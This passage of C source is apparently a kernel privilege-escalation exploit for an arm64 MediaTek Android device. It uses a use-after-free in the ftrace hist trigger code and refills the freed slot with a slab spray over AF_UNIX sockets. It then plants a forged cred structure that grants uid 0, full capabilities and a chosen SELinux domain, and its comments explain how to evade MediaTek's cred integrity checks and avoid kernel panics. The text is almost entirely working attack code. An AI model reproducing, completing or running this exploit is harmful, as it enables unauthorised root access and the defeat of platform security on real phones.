		p64(b, TRIG_OFF + EVD_OPS, pay + OPS_OFF);
		p64(b, OPS_OFF + ETO_FREE, 0);
		/* with a complete image the node may reference the fake htd itself;
		 * that is what find_var() ends up walking, and it is valid */
		p64(b, TRIG_OFF + EVD_PRIV, g_fullhtd ? pay : h3t);
		p64(b, TRIG_OFF + EVD_LIST, pay + 0x138);
		p64(b, TRIG_OFF + EVD_LIST + 8, pay + 0x138);
		p64(b, TRIG_OFF + 0x0, ~0UL);		/* count = -1, unsigned long on this arm64 build */
		p32(b, TRIG_OFF + 0x8, 2);		/* ref=2: free() must not kfree this */
	}
	memcpy(b + 0x520, "qqq", 4);
	memcpy(b + 0x540, "zzz", 4);
	memcpy(b + 0x560, "val", 4);
	memcpy(b + 0x570, "int", 4);
	if (with_cred) {
		p64(b, CRED_OFF + 0x00, 0x1000);			/* usage */
		if (g_fsuid_only || g_caps_only) {
			/* Keep uid/euid/suid/... exactly as they were.
			 * FSUID-ONLY additionally sets fsuid=0; CAPS-ONLY keeps
			 * fsuid/fsgid and the SELinux SID too, because MediaTek's
			 * MKP task_cred sharebuf records and compares them.
			 * On both paths only capabilities are added. */
			for (i = 0; i < 8; i++) p32(b, CRED_OFF + 0x04 + 4 * i, old->id[i]);
			if (!g_caps_only)
				p32(b, CRED_OFF + 0x1c, 0);	/* fsuid */
			p32(b, CRED_OFF + 0x24, old->securebits);
		} else {
			p32(b, CRED_OFF + 0x04, (g_uid0 || g_realuid0) ? 0 : FAKE_UID);	/* uid */
			p32(b, CRED_OFF + 0x08, 0);			/* gid */
			p32(b, CRED_OFF + 0x0c, g_uid0 ? 0 : FAKE_UID);	/* suid */
			p32(b, CRED_OFF + 0x10, 0);			/* sgid */
			p32(b, CRED_OFF + 0x14, g_uid0 ? 0 : FAKE_UID);	/* euid */
			p32(b, CRED_OFF + 0x18, 0);			/* egid */
			p32(b, CRED_OFF + 0x1c, g_uid0 ? 0 : FAKE_UID);	/* fsuid */
			p32(b, CRED_OFF + 0x20, 0);			/* fsgid */
		}
		p64(b, CRED_OFF + C_CAP_INH, g_uid0 ? CAPFULL : g_caps);
		p64(b, CRED_OFF + C_CAP_PERM, g_uid0 ? CAPFULL : g_caps);
		p64(b, CRED_OFF + C_CAP_EFF, g_uid0 ? CAPFULL : g_caps);
		p64(b, CRED_OFF + C_CAP_BSET, g_uid0 ? CAPFULL : g_caps);
		p64(b, CRED_OFF + C_CAP_AMB, g_uid0 ? CAPFULL : g_caps);
		if (g_sec_sid) {
		/* fake struct task_security_struct inside the payload: osid/sid both
		 * set, so the process lands in that domain as soon as the swap lands */
		p32(b, 0x5D0, (unsigned)g_sec_sid);
		p32(b, 0x5D4, (unsigned)g_sec_sid);
		p64(b, CRED_OFF + C_SECURITY, pay + 0x5D0);
	} else {
		p64(b, CRED_OFF + C_SECURITY, old->security);
	}
		p64(b, CRED_OFF + C_USER, old->user);
		p64(b, CRED_OFF + C_USER_NS, old->user_ns);
		p64(b, CRED_OFF + C_UCOUNTS, old->ucounts);
		p64(b, CRED_OFF + C_GROUP, old->group);
	}
	return 0;
}

/* ---------- walks ---------- */
static int named_h1(unsigned long *out)
{
	unsigned long node, td;
	int i;
	/* newest first: save_named_trigger() appends, and our h1x is the newest */
	if (kr64(S_NAMED_TRIGGERS + 8, &node)) return -1;
	for (i = 0; i < 8; i++) {
		char nm[16];
		unsigned long namep = 0, cops = 0;
		if ((node >> 48) != 0xffff) break;
		td = node - EVD_NAMED;
		if (kr64(td + EVD_NAME, &namep) || !namep) break;
		nm[0] = 0;
		if (kstr(namep, nm, 12) == 0 && !strncmp(nm, "name=h1x", 8)) {
			kr64(td + EVD_CMDOPS, &cops);
			if (cops == S_TRIGGER_HIST_CMD) return kr64(td + EVD_PRIV, out);
		}
		if (kr64(td + EVD_NAMED + 8, &node)) break;	/* prev */
	}
	return -1;
}
static unsigned long g_fp_cache;
static unsigned char g_trig_tmpl[TRIG_LEN];
static int g_have_tmpl;
static int g_write_failed;
/* the same slab slots tend to come back for the next H1/H2, so remember the
 * last addresses and validate them with one read each instead of walking */
static unsigned long g_pay_hint, g_h3t_hint;
static int g_have_pay, g_have_h3t;
static int find_fpower(unsigned long pay, unsigned long *fp_out)
{
	unsigned long fp = 0, call = 0, class = 0, sysp = 0;
	char sys[12];
	if (g_fp_cache) { *fp_out = g_fp_cache; return 0; }
	if (kr64(pay + HTD_EVENT_FILE, &fp) || (fp >> 48) != 0xffff) return -1;
	if (kr64(fp + TEF_CALL, &call) || (call >> 48) != 0xffff) return -1;
	if (kr64(call + TEC_CLASS, &class) || (class >> 48) != 0xffff) return -1;
	if (kr64(class + TCL_SYSTEM, &sysp) || !sysp) return -1;
	if (kstr(sysp, sys, 12) || strncmp(sys, "power", 5)) return -1;
	*fp_out = fp;
	g_fp_cache = fp;
	return 0;
}
/* newest trigger first: the field-var hist created by our own H2 is the head */
static int find_h3(unsigned long fp, unsigned long pay, unsigned long *h3t, unsigned long *h3priv)
{
	unsigned long h = fp + TEF_TRIGGERS, node = 0, td;
	int i;
	/* tail first: the field-var hist created by our H2 is the newest entry */
	if (kr64(h + 8, &node)) return -1;
	for (i = 0; i < 24; i++) {
		unsigned long prv = 0, cops = 0, ef = 0;
		if (node == h || (node >> 48) != 0xffff) break;
		td = node - EVD_LIST;
		if (kr64(td + EVD_PRIV, &prv) || kr64(td + EVD_CMDOPS, &cops)) break;
		if (prv && prv != pay &&
		    kr64(prv + HTD_EVENT_FILE, &ef) == 0 && ef == fp) {
			*h3t = td;
			if (h3priv) *h3priv = prv;
			return 0;
		}
		if (kr64(td + EVD_LIST + 8, &node)) break;	/* prev */
	}
	return -1;
}
static int find_task_pid(int want, unsigned long *task_out)
{
	unsigned long head = S_INIT_TASK + T_TASKS, node = 0;
	int i;
	/* newest tasks sit at tasks.prev: our freshly forked child is 1-2 steps */
	if (kr64(head + 8, &node)) return -1;
	if (g_dbg) printf("  ft: head=0x%lx newest=0x%lx\n", head, node);
	for (i = 0; i < 64 && node && node != head; i++) {
		unsigned long task, pidv = 0;
		if ((node >> 48) != 0xffff) break;
		task = node - T_TASKS;
		if (g_dbg && i < 6) { unsigned long q = 0; kr64(task + T_PID, &q); printf("  ft: back[%d] task=0x%lx pid=%d want=%d\n", i, task, (int)(q & 0xffffffff), want); }
		if (kr64(task + T_PID, &pidv) == 0 && (int)(pidv & 0xffffffff) == want) {
			*task_out = task;
			return 0;
		}
		if (kr64(task + T_TASKS + 8, &node)) break;
	}
	if (kr64(head, &node)) return -1;
	for (i = 0; i < 400; i++) {
		unsigned long task, pidv = 0;
		if ((node >> 48) != 0xffff || node == head) break;
		task = node - T_TASKS;
		if (g_dbg && i < 6) { unsigned long q = 0; kr64(task + T_PID, &q); printf("  ft: fwd[%d] task=0x%lx pid=%d\n", i, task, (int)(q & 0xffffffff)); }
		if (kr64(task + T_PID, &pidv) == 0 && (int)(pidv & 0xffffffff) == want) {
			*task_out = task;
			return 0;
		}
		if (kr64(node, &node)) break;
	}
	return -1;
}

static int find_task(unsigned long *task_out)
{
	unsigned long head = S_INIT_TASK + T_TASKS, node = 0;
	int pid = getpid(), i;
	/* our process is the newest task: walk backwards from init_task.tasks.prev */
	if (kr64(head + 8, &node)) return -1;
	for (i = 0; i < 160; i++) {
		unsigned long task, pidv = 0;
		if ((node >> 48) != 0xffff || node == head) break;
		task = node - T_TASKS;
		if (kr64(task + T_PID, &pidv) == 0 && (int)(pidv & 0xffffffff) == pid) {
			printf("task found after %d steps (backward)\n", i + 1);
			*task_out = task;
			return 0;
		}
		if (kr64(task + T_TASKS + 8, &node)) break;
	}
	if (kr64(head, &node)) return -1;
	for (i = 0; i < 200; i++) {
		unsigned long task, pidv = 0;
		if ((node >> 48) != 0xffff || node == head) break;
		task = node - T_TASKS;
		if (kr64(task + T_PID, &pidv) == 0 && (int)(pidv & 0xffffffff) == pid) {
			*task_out = task;
			return 0;
		}
		if (kr64(node, &node)) break;
	}
	return -1;
}

/* ---------- prep / fire ---------- */
struct prep { unsigned long pay, h3t, T, V; char name[24]; int tx, rx; struct htd_ref htd; };


/* short-circuit gate: one flat read of tp->sckey (no pointer chasing) as the
 * per-round filter, then the remaining five fields only when it matches */
static int gate_sckey(const struct prep *p)
{
	unsigned long v = 0;
	if (kr64(p->pay + 0x598, &v)) return -1;
	return v == p->T ? 0 : -1;
}

static int gate_rest5(const struct prep *p)
{
	struct { unsigned long addr, want; } chk[5];
	unsigned i;
	chk[0].addr = p->pay + 0x0E0; chk[0].want = p->pay + 0x100;
	chk[1].addr = p->pay + 0x110; chk[1].want = p->pay + 0x200;
	chk[2].addr = p->pay + 0x128; chk[2].want = S_GLOBAL_TRACE;
	chk[3].addr = p->pay + 0x210; chk[3].want = p->pay + 0x300;
	chk[4].addr = p->pay + 0x218; chk[4].want = p->pay + 0x580;
	for (i = 0; i < 5; i++) {
		unsigned long v = 0;
		if (kr64(chk[i].addr, &v) || v != chk[i].want) return -1;
	}
	return 0;
}

static int g_verify_readfail;
static int verify_quick(struct prep *p)
{
	g_verify_readfail = 0;
	/* Reference gates the delete on ~15 field checks; two (as we had) let a
	 * foreign object pass by luck and the delete then oopses in find_var.
	 * Check the fields that only our payload can satisfy. */
	struct { const char *tag; unsigned long addr, want, mask; } chk[] = {
		{"htd->file",   p->pay + 0x0E0, p->pay + 0x100, ~0UL},
		{"file->call",  p->pay + 0x110, p->pay + 0x200, ~0UL},
		{"file->tr",    p->pay + 0x128, S_GLOBAL_TRACE, ~0UL},
		{"call->class", p->pay + 0x210, p->pay + 0x300, ~0UL},
		{"call->tp",    p->pay + 0x218, p->pay + 0x580, ~0UL},
		{"tp->sckey",   p->pay + 0x598, p->T, ~0UL},
		/* the delete path walks htd->fields[] with htd->n_fields; if the slot
		 * holds someone else's hist_trigger_data these counters/fields disagree
		 * with our image and the delete is guaranteed to oops in find_var */
		/* n_vals|n_keys and n_fields|n_vars are adjacent u32 pairs: one 8-byte read each */
		{"htd->nv|nk",     p->pay + HTD_NVALS,
		 g_fullhtd ? (((unsigned long)p->htd.nk << 32) | p->htd.nv) : 0, ~0UL},
		{"htd->nf|nvars",  p->pay + HTD_NFIELDS,
		 g_fullhtd ? (((unsigned long)p->htd.nvars << 32) | p->htd.nf) : 0, ~0UL},
		{"trig->ops",     p->pay + TRIG_OFF + EVD_OPS, g_realtrig ? 0 : p->pay + OPS_OFF, ~0UL},
		{"ops->free",     p->pay + OPS_OFF + ETO_FREE, 0, ~0UL},
		{"htd->fields[0]", p->pay + HTD_FIELDS, g_fullhtd ? p->htd.f[0] : 0, ~0UL},
	};
	unsigned i;
	if (g_kfast == 1) {
		/* one syscall batch + one trace read instead of 13+ separate reads */
		unsigned n = sizeof chk / sizeof chk[0];
		unsigned nf = (g_fullhtd && p->htd.nf) ? p->htd.nf : 0;
		if (n + nf <= 32) {
			unsigned long ad[32], vals[32];
			for (i = 0; i < n; i++) ad[i] = chk[i].addr;
			for (i = 0; i < nf; i++) ad[n + i] = p->pay + HTD_FIELDS + 8 * i;
			if (kfast_read_many(ad, vals, (int)(n + nf)) == 0) {
				for (i = 0; i < n; i++)
					if ((vals[i] & chk[i].mask) != chk[i].want) {
						if (g_dbg) printf("  verify: %s 0x%lx != 0x%lx\n", chk[i].tag, vals[i], chk[i].want);
						return -1;
					}
				for (i = 0; i < nf; i++)
					if (vals[n + i] != p->htd.f[i]) {
						if (g_dbg) printf("  verify: htd->fields[%u] 0x%lx != 0x%lx\n", i, vals[n + i], p->htd.f[i]);
						return -1;
					}
				if (g_timing) printf("  verify: batch n=%u ok\n", n + nf);
				return 0;
			}
		}
		if (g_timing) printf("  verify: batch failed -> per-read\n");
	}
	{	/* slow path: pair adjacent qwords into one 16-byte wide read */
		unsigned n = sizeof chk / sizeof chk[0];
		unsigned nf = (g_fullhtd && p->htd.nf) ? p->htd.nf : 0;
		unsigned nchk = g_fullhtd ? n - 1 : n;	/* fields[0] is covered by the nf loop */
		if (nchk + nf <= 32) {
			unsigned long ad[32], vals[32];
			unsigned m = 0;
			for (i = 0; i < nchk; i++) ad[m++] = chk[i].addr;
			for (i = 0; i < nf; i++) ad[m++] = p->pay + HTD_FIELDS + 8 * i;
			if (kr_read_set(ad, vals, (int)m) == 0) {
				for (i = 0; i < nchk; i++)
					if ((vals[i] & chk[i].mask) != chk[i].want) {
						if (g_dbg) printf("  verify: %s 0x%lx != 0x%lx\n", chk[i].tag, vals[i], chk[i].want);
						return -1;
					}
				for (i = 0; i < nf; i++)
					if (vals[nchk + i] != p->htd.f[i]) {
						if (g_dbg) printf("  verify: htd->fields[%u] 0x%lx != 0x%lx\n", i, vals[nchk + i], p->htd.f[i]);
						return -1;
					}
				if (g_timing) printf("  verify: wide n=%u ok\n", m);
				return 0;
			}
			if (g_timing) printf("  verify: wide FAIL -> per-read\n");
		}
	}
	for (i = 0; i < sizeof chk / sizeof chk[0]; i++) {
		unsigned long v = 0;
		if (kr64(chk[i].addr, &v)) { g_verify_readfail++; if (g_dbg) printf("  verify: %s read failed\n", chk[i].tag); return -1; }
		if ((v & chk[i].mask) != chk[i].want) {
			if (g_dbg) printf("  verify: %s 0x%lx != 0x%lx\n", chk[i].tag, v, chk[i].want);
			return -1;
		}
	}
	if (g_fullhtd) {
		for (i = 0; i < p->htd.nf; i++) {
			unsigned long v = 0;
			if (kr64(p->pay + HTD_FIELDS + 8 * i, &v) || v != p->htd.f[i]) {
				if (g_dbg) printf("  verify: htd->fields[%u] 0x%lx != 0x%lx\n",
						i, v, p->htd.f[i]);
				return -1;
			}
		}
	}
	return 0;
}
static int verify_full(struct prep *p)
{
	struct { const char *tag; unsigned long addr, want, mask; } chk[] = {
		{"htd->file",     p->pay + 0x0E0, p->pay + 0x100, ~0UL},
		{"file->call",    p->pay + 0x110, p->pay + 0x200, ~0UL},
		{"file->tr",      p->pay + 0x128, S_GLOBAL_TRACE, ~0UL},
		{"file->trig",    p->pay + 0x138, g_realtrig ? p->pay + GUARD_OFF + EVD_LIST
							      : p->pay + TRIG_OFF + EVD_LIST, ~0UL},
		{"call->class",   p->pay + 0x210, p->pay + 0x300, ~0UL},
		{"call->tp",      p->pay + 0x218, p->pay + 0x580, ~0UL},
		{"class->probe",  p->pay + 0x308, g_probe0 ? 0 : p->pay + 0x5F0, ~0UL},
		{"class->reg",    p->pay + 0x318, S_TE_REG_JT ? S_TE_REG_JT : S_TRACE_EVENT_REG, ~0UL},
		{"tp->sckey",     p->pay + 0x598, p->T, ~0UL},
		{"tp->iter",      p->pay + 0x5A8, p->V, ~0UL},
		{"tp->funcs",     p->pay + 0x5C0, p->pay + 0x620, ~0UL},
		{"funcs[0]",      p->pay + 0x620, p->pay + 0x5F0, ~0UL},
		{"funcs[1]",      p->pay + 0x628, p->pay + 0x100 + (g_nofunc ? 8 : 0), ~0UL},
		/* fake hist_trigger_data self-consistency (32-bit members masked) */
		{"htd->n_vals",   p->pay + HTD_NVALS,   p->htd.nv,    0xffffffffUL},
		{"htd->n_keys",   p->pay + HTD_NKEYS,   p->htd.nk,    0xffffffffUL},
		{"htd->n_fields", p->pay + HTD_NFIELDS, p->htd.nf,    0xffffffffUL},
		{"htd->n_vars",   p->pay + HTD_NVARS,   p->htd.nvars, 0xffffffffUL},
		{"htd->fields[0]",p->pay + HTD_FIELDS,  p->htd.f[0],  ~0UL},
		{"htd->fields[1]",p->pay + HTD_FIELDS + 8, p->htd.f[1], ~0UL},
		{"htd->n_var_refs", p->pay + HTD_NVARREF, 0, 0xffffffffUL},
		{"htd->n_actions",  p->pay + HTD_NACT,    0, 0xffffffffUL},
		{"htd->n_field_vars", p->pay + HTD_NFVAR, 0, 0xffffffffUL},
		{"htd->n_fvh",    p->pay + HTD_NFVH,    0, 0xffffffffUL},
		{"trig->ops",     p->pay + TRIG_OFF + EVD_OPS,    g_realtrig ? 0 : p->pay + OPS_OFF, ~0UL},
		{"ops->free",     p->pay + OPS_OFF + ETO_FREE,     0, ~0UL},
		{"trig->cmd_ops", p->pay + TRIG_OFF + EVD_CMDOPS, g_realtrig ? 0 : S_TRIGGER_HIST_CMD, ~0UL},
		{"trig->priv",    p->pay + TRIG_OFF + EVD_PRIV,   g_realtrig ? 0 : p->pay, ~0UL},
	};
	unsigned k;
	int bad = 0;
	for (k = 0; k < sizeof chk / sizeof chk[0]; k++) {
		unsigned long v = 0;
		if (kr64(chk[k].addr, &v) || (v & chk[k].mask) != chk[k].want) {
			if (g_dbg) printf("  verify %s got=0x%lx want=0x%lx\n", chk[k].tag, v, chk[k].want);
			bad = -1;
		}
	}
	if (g_fullhtd) {
		for (k = 0; k < p->htd.nf; k++) {
			unsigned long v = 0;
			if (kr64(p->pay + HTD_FIELDS + 8 * k, &v) || v != p->htd.f[k]) {
				if (g_dbg) printf("  verify htd->fields[%u] got=0x%lx want=0x%lx\n",
						k, v, p->htd.f[k]);
				bad = -1;
			}
		}
	}
	return bad;
}


static long spray_percpu(int pairs[][2], int npairs, const void *pl, long n)
{
	cpu_set_t saved, one;
	long per_cpu, i, made = 0;
	int c, b;
	if (npairs < 1 || pairs[0][0] < 0) return 0;
	if (sched_getaffinity(0, sizeof saved, &saved) < 0) return 0;
	per_cpu = n / 8;
	if (per_cpu < 1) per_cpu = 1;
	for (c = 0; c < 8; c++) {
		if (!CPU_ISSET(c, &saved)) continue;
		CPU_ZERO(&one);
		CPU_SET(c, &one);
		if (sched_setaffinity(0, sizeof one, &one) != 0) continue;
		for (i = 0; i < per_cpu; i++) {
			b = (int)(i % npairs);
			if (pairs[b][0] < 0) continue;
			if (send(pairs[b][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) == PAYLOAD_LEN)
				made++;
		}
	}
	sched_setaffinity(0, sizeof saved, &saved);
	return made;
}

static int do_prep(struct prep *p, const char *name, unsigned long T, unsigned long V,
		   const struct oldcred *old, int with_cred)
{
	static struct sprayer sp[8];	/* survives do_prep: do_fire() freezes/hands over */
	int nsp = 0;
	unsigned char *pl, trig[TRIG_LEN];
	unsigned long fp = 0;
	memset(trig, 0, sizeof trig);
	char cmd[256];
	int round, made = 0, ok = 0, pairs[NPAIR][2];

	long t0 = now_ms(), t1 = 0, t2 = 0, t3 = 0, t4 = 0;
	memset(p, 0, sizeof *p);
	snprintf(p->name, sizeof p->name, "%s", name);
	memset(pairs, 0xff, sizeof pairs);
	pin_cpu_auto();
	/* drop leftovers from an earlier attempt on this boot: a stale field-var hist
	 * on the power event makes find_h3() return the wrong node */
	wf(POW, "!hist:name=h1x:keys=common_pid");
	wf(POW, "!hist:keys=common_pid:synthetic_val=val");
	if (wf_timed(POW, "hist:name=h1x:keys=common_pid", "h1_new") < 0) {
		printf("prep: H1 failed errno=%d\n", g_wf_err);
		dump_file(POW, "power trigger");
		return -1;
	}
	if (g_have_pay) {
		unsigned long ef = 0;
		if (kr64(g_pay_hint + HTD_EVENT_FILE, &ef) == 0 && ef && ef == g_fp_cache)
			p->pay = g_pay_hint;
		else
			g_have_pay = 0;
	}
	if (g_timing) printf("  step %s: +%ldms before walk\n", name, now_ms() - t0);
	g_site = SITE_H1;
	if (!g_have_pay && named_h1(&p->pay)) { printf("prep: h1 walk failed\n"); wf(POW, "!hist:name=h1x:keys=common_pid"); return -1; }
	if (g_timing) printf("  step %s: +%ldms after named_h1\n", name, now_ms() - t0);
	g_site = SITE_FPOWER;
	if (find_fpower(p->pay, &fp)) { printf("prep: fpower walk failed\n"); wf(POW, "!hist:name=h1x:keys=common_pid"); return -1; }
	snprintf(cmd, sizeof cmd,
		 "hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)", name);
	if (g_timing) printf("  step %s: +%ldms after find_fpower\n", name, now_ms() - t0);
	if (wf_timed(RSS, cmd, "h2_new") < 0) {
		printf("prep: H2 failed errno=%d\n", g_wf_err);
		dump_file(RSS, "rss_stat trigger");
		wf(POW, "!hist:name=h1x:keys=common_pid");
		return -1;
	}
	t1 = now_ms();
	unsigned long h3priv = 0;
	if (g_have_h3t) {
		/* Reuse the previous cycle's H3 trigger node only if it is still a
		 * *live* edge of the power trigger list.  A removed node keeps its
		 * cmd_ops/priv bytes and list_del_rcu() only poisons prev, so the old
		 * check accepted last cycle's freed node whenever the allocator had
		 * not reused it yet - htd_complete then copied a spent htd and the
		 * prep died on "fields[0] is not a live pointer" (seen on the phone,
		 * rbench cycle 24).  prev != LIST_POISON2 proves the node is linked
		 * in a live list; event_file == fp proves the htd is the H3 of this
		 * event. */
		unsigned long cops = 0, prv = 0, ef = 0, prev = 0;
		if (kr64(g_h3t_hint + EVD_CMDOPS, &cops) || cops != S_TRIGGER_HIST_CMD ||
		    kr64(g_h3t_hint + EVD_PRIV, &prv) || !prv || prv == p->pay ||
		    kr64(g_h3t_hint + EVD_LIST + 8, &prev) || prev == 0xdead000000000122UL ||
		    kr64(prv + HTD_EVENT_FILE, &ef) || ef != fp) {
			g_have_h3t = 0;
		} else {
			p->h3t = g_h3t_hint;
			h3priv = prv;
		}
	}
	if (g_timing) printf("  step %s: +%ldms after h2_new\n", name, now_ms() - t0);
	g_site = SITE_H3;
	if (!g_have_h3t && find_h3(fp, p->pay, &p->h3t, &h3priv)) {
		printf("prep: h3 walk failed\n");
		return -1;
	}
	if (getenv("EK_PRECOND")) {	/* diagnostic: 2 slow reads per prep, off by default */
		unsigned long prv = 0, efp = 0;
		kr64(p->h3t + EVD_PRIV, &prv);
		if (prv) kr64(prv + HTD_EVENT_FILE, &efp);
		printf("  precond %s: h1_htd=0x%lx h2=1 h3=0x%lx h3.event_file=0x%lx%s\n",
		       name, p->pay, p->h3t, efp,
		       efp == fp ? "" : "  <-- MISMATCH");
	}
	g_pay_hint = p->pay; g_have_pay = 1;
	g_h3t_hint = p->h3t; g_have_h3t = 1;
	if (T == 0) { T = p->pay + SELFTEST_OFF; V = MAGIC; }
	if (V == 1 && g_cred_sentinel) V = p->pay + CRED_OFF;
	p->T = T;
	p->V = V;
	stage("prep %s: pay=0x%lx h3t=0x%lx", name, p->pay, p->h3t);
	if (g_timing) printf("  OBS %s: slab(after H1+H2)=%ld pay=0x%lx\n", name, slab2k(), p->pay);
	if (getenv("EK_LAT")) {	/* latency probe: off by default (1 slow read per prep) */
		unsigned long q = 0;
		long t0 = now_ms();
		kr64(S_INIT_TASK, &q);
		if (g_timing) printf("  lat %s: one read = %ldms\n", name, now_ms() - t0);
	}

	pl = malloc(PAYLOAD_LEN);
	if (!pl) return -1;
	if (!g_shm) {
		g_shm = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
			     MAP_SHARED | MAP_ANONYMOUS, -1, 0);
		if (g_shm == MAP_FAILED) g_shm = NULL;
	}
	if (!g_realtrig && !g_fullhtd) {
		/* read the real event_trigger_data once, then reuse it: only
		 * private_data (the H3 hist_trigger_data pointer) changes per prep,
		 * and find_h3 already read it for us.  Saves ~8 reads every write.
		 * (with a complete htd image the node is built from scratch, so the
		 * template is not needed at all) */
		/* template cache: ON by default, EK_TMPL=0 disables it.
		 * getenv() returns non-NULL even for "0", hence the e[0] test. */
		{
			const char *e = getenv("EK_TMPL");
			int use_tmpl = (!e || e[0] != '0');
			if (!g_have_tmpl || !use_tmpl) {
				if (g_timing) printf("  step %s: +%ldms after find_h3\n", name, now_ms() - t0);
				g_site = SITE_KREAD;
				if (kread(p->h3t, trig, TRIG_LEN)) {
					printf("prep: cannot read the real event_trigger_data\n");
					free(pl);
					wf(POW, "!hist:name=h1x:keys=common_pid");
					return -1;
				}
				memcpy(g_trig_tmpl, trig, TRIG_LEN);
				g_have_tmpl = 1;
			} else {
				memcpy(trig, g_trig_tmpl, TRIG_LEN);
				if (getenv("EK_TMPLCHK")) {
					/* prove which bytes actually differ between the cached
					 * template and a freshly read one */
					unsigned char fresh[TRIG_LEN];
					int k, diff = 0;
					if (kread(p->h3t, fresh, TRIG_LEN) == 0) {
						for (k = 0; k < (int)sizeof fresh; k++)
							if (fresh[k] != g_trig_tmpl[k]) {
								if (diff < 6)
									printf("  tmpl diff @0x%x: cached=0x%02x fresh=0x%02x\n",
									       k, g_trig_tmpl[k], fresh[k]);
								diff++;
							}
						printf("  tmpl diff total=%d bytes\n", diff);
					}
				}
			}
			memcpy(trig + EVD_PRIV, &h3priv, sizeof h3priv);
		}
	}
	if (g_fullhtd) {
		trig[0] = 0;	/* unused: the node is built field by field */
	}
	if (build_payload(pl, p->pay, p->h3t, h3priv, trig, T, V, old,
			  with_cred, &p->htd) < 0) {
		char del[256];
		printf("prep: refusing incomplete fake hist_trigger_data\n");
		{
			unsigned long d[6];
			kr64(p->pay + 0x0E0, &d[0]); kr64(p->pay + 0x110, &d[1]);
			kr64(p->pay + 0x128, &d[2]); kr64(p->pay + 0x210, &d[3]);
			kr64(p->pay + 0x218, &d[4]); kr64(p->pay + 0x598, &d[5]);
			printf("  refuse dump: pay=0x%lx T=0x%lx\n", p->pay, p->T);
			printf("  [E0]=0x%lx (want 0x%lx)\n", d[0], p->pay + 0x100);
			printf("  [110]=0x%lx (want 0x%lx)\n", d[1], p->pay + 0x200);
			printf("  [128]=0x%lx (want 0x%lx)\n", d[2], S_GLOBAL_TRACE);
			printf("  [210]=0x%lx (want 0x%lx)\n", d[3], p->pay + 0x300);
			printf("  [218]=0x%lx (want 0x%lx)\n", d[4], p->pay + 0x580);
			printf("  [598]=0x%lx (want T)\n", d[5]);
		}
	if (g_shm) memcpy(g_shm, pl, PAYLOAD_LEN);	/* sprayer children read this */
		snprintf(del, sizeof del,
			 "!hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
			 name);
		/* H1 is still live here, so remove H2 first and then H1. */
		wf(RSS, del);
		wf(POW, "!hist:name=h1x:keys=common_pid");
		sprayers_stop(sp, nsp);		/* children are still blocked on go */
		pfast_cleanup();
		free(pl);
		return -1;
	}
	if (g_fullhtd)
		printf("  htd %s: n_vals=%u n_keys=%u n_fields=%u n_vars=%u f0=0x%lx f1=0x%lx f2=0x%lx\n",
		       name, p->htd.nv, p->htd.nk, p->htd.nf, p->htd.nvars,
		       p->htd.f[0], p->htd.f[1], p->htd.f[2]);
	/* one socketpair is enough: 512 sends per round already fills the freed
	 * slot, and 24 pairs each with a 16 MB buffer is pure syscall overhead */
	{
		int big = 16 << 20;
		if (g_timing) printf("  step %s: +%ldms after trig read\n", name, now_ms() - t0);
		if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pairs[0]) < 0) {
			pairs[0][0] = pairs[0][1] = -1;
		} else {
			int q, bs = 8 << 20;
			setsockopt(pairs[0][0], SOL_SOCKET, SO_SNDBUF, &big, sizeof big);
			setsockopt(pairs[0][1], SOL_SOCKET, SO_RCVBUF, &big, sizeof big);
			g_npair = 1;
			for (q = 1; q < NPAIR; q++) {
				if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pairs[q]) < 0) break;
				setsockopt(pairs[q][0], SOL_SOCKET, SO_SNDBUF, &bs, sizeof bs);
				setsockopt(pairs[q][1], SOL_SOCKET, SO_RCVBUF, &bs, sizeof bs);
				g_npair++;
			}
		}
	}
	{
		unsigned long pre = 0;
		if (kr64(p->pay + HTD_EVENT_FILE, &pre) == 0 && g_dbg)
			printf("  pre-delete: pay=0x%lx htd->file=0x%lx\n", p->pay, pre);
	}
	{
		/* never fork sprayers while this process carries a fake cred: a child
		 * exiting with it walks the cred teardown path that has panicked this
		 * kernel before.  uid 0 here means we are already swapped. */
		/* shell is uid 2000; anything else means the cred has been swapped to
		 * the fake one.  Forking then hands the fake cred to children whose
		 * exit walks the teardown path that has killed this kernel.  FORCE
		 * must not override this. */
		if ((getuid() != 0 || geteuid() != 0 || getenv("EK_FORCE_SPRAY")) && !getenv("EK_NOSPRAY")) {
			/* the children read the payload from the shared page: fill it
			 * (until 2026-12-15 only the refuse path copied it, so every
			 * child sprayed zero pages) */
			if (g_shm) memcpy(g_shm, pl, PAYLOAD_LEN);
			sprayers_start(sp, &nsp, g_shm ? g_shm : pl, PAYLOAD_LEN, 0);
		}
		if (g_timing) printf("  sprayers: %d cpu(s) armed\n", nsp);
		/* cheap poller for pay+0xE0, built before the delete so the capture
		 * phase performs no hist allocation at all */
		if (nsp > 0 && !getenv("EK_OLDRECL"))
			pfast_setup(p->pay + 0x0E0);
		/* pin BEFORE the delete: the freed htd lands on this CPU's
		 * kmalloc-2048 freelist and the spray must allocate there */
		(void)pick_fast_cpu();	/* measured fastest core, then free+spray there */
		pin_window_enter();
		int rc = wf_timed(POW, "!hist:name=h1x:keys=common_pid", "h1_del");
		if (g_dbg) {
			static char tb[2048];
			printf("  del H1 rc=%d\n", rc);
			if (rf(POW, tb, sizeof tb) > 0)
				printf("  power trig now: %s\n", strstr(tb, "h1x") ? "h1x STILL PRESENT" : "h1x gone");
		}
		if (rc < 0) {
			printf("prep: del H1 failed\n");
			pin_window_exit();
			sprayers_stop(sp, nsp);
			pfast_cleanup();
			if (pairs[0][0] >= 0) close(pairs[0][0]);
			if (pairs[0][1] >= 0) close(pairs[0][1]);
			free(pl);
			return -1;
		}
		{	/* the write can return 0 without removing anything (name mismatch):
			 * then the htd is never freed and no amount of spraying can win.
			 * Detect it and roll back safely - H1 is still alive, so removing
			 * H2 here is legal and leaves the kernel clean. */
			static char ptb[4096];
			if (rf(POW, ptb, sizeof ptb) > 0 && strstr(ptb, "name=h1x")) {
				printf("prep: del_h1 was a no-op (trigger still present) - clean abort\n");
				{
					char del[256];
					snprintf(del, sizeof del,
						 "!hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
						 name);
					wf(RSS, del);
					wf(POW, "!hist:name=h1x:keys=common_pid");
				}
				pin_window_exit();
				sprayers_stop(sp, nsp);
				pfast_cleanup();
				if (pairs[0][0] >= 0) close(pairs[0][0]);
